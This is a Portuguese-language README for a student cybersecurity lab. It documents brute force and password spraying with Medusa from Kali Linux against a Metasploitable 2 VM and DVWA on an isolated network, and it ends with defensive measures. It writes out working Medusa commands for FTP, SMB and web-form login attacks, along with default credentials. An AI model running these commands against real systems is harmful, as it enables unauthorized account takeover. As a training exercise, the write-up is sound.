# Simulação de Brute Force com Kali Linux e Medusa

Repositório criado para entregar o desafio prático de cibersegurança da DIO. O objetivo aqui foi testar e entender na prática como funcionam ataques de força bruta e *password spraying* em alguns serviços comuns, além de anotar como proteger os sistemas contra isso.

## Ambiente usado nos testes

Para não correr riscos e manter tudo isolado, usei duas máquinas virtuais no VirtualBox configuradas em rede interna (*Host-Only*):

* **Atacante:** Kali Linux (`192.168.56.102`) rodando a ferramenta Medusa.
* **Alvo:** Metasploitable 2 (`192.168.56.101`), que já vem com várias falhas propositais para estudo.

## Arquivos do repositório

* `usuarios.txt`: lista curta com alguns nomes de usuários padrão para teste.
* `senhas.txt`: lista básica com senhas fracas e comuns.

## Testes realizados

### 1. Brute Force no FTP
Testei as listas de usuários e senhas contra o serviço FTP do Metasploitable:

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp
```

Como o alvo usa credenciais padrão, o Medusa encontrou o acesso rapidamente (`msfadmin` / `msfadmin`) e retornou `[SUCCESS]` no terminal.

### 2. Password Spraying no SMB
Em vez de testar várias senhas em um usuário só (o que costuma bloquear a conta), usei a opção `-p` minúscula para testar uma única senha (`msfadmin`) em todos os usuários da lista ao mesmo tempo:

```bash
medusa -h 192.168.56.101 -U usuarios.txt -p msfadmin -M smbnt
```

### 3. Formulário Web (DVWA)
Para testar o login da aplicação web DVWA, o comando aponta para a página de login e verifica quando a mensagem de erro deixa de aparecer na resposta:

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M web-form -m FORM:"dvwa/login.php" -m DENY-SIGNAL:"Login failed" -m FORM-DATA:"post?username=&password=&Login=Login"
```

## Como evitar esse tipo de ataque

Algumas medidas básicas que evitam que esses testes funcionem em um ambiente real:

* **Bloqueio de tentativas:** travar o login por alguns minutos depois de 3 ou 5 erros seguidos.
* **Autenticação em dois fatores (MFA):** exigir um código extra além da senha.
* **Fail2Ban:** ferramenta que lê os logs e bloqueia no firewall o IP de quem fica tentando adivinhar senha.
* **Trocar senhas padrão:** nunca deixar usuários como `admin` ou `msfadmin` com a senha original de fábrica.
* **Evitar FTP puro:** dar preferência para SFTP, que tem criptografia.

## O que aprendi
O laboratório deixa bem claro como é rápido quebrar senhas fracas ou padrão usando ferramentas automatizadas. Na prática, depender apenas de senha não segura mais nada — o ideal é sempre combinar bloqueio de tentativas, monitoramento de IP e MFA.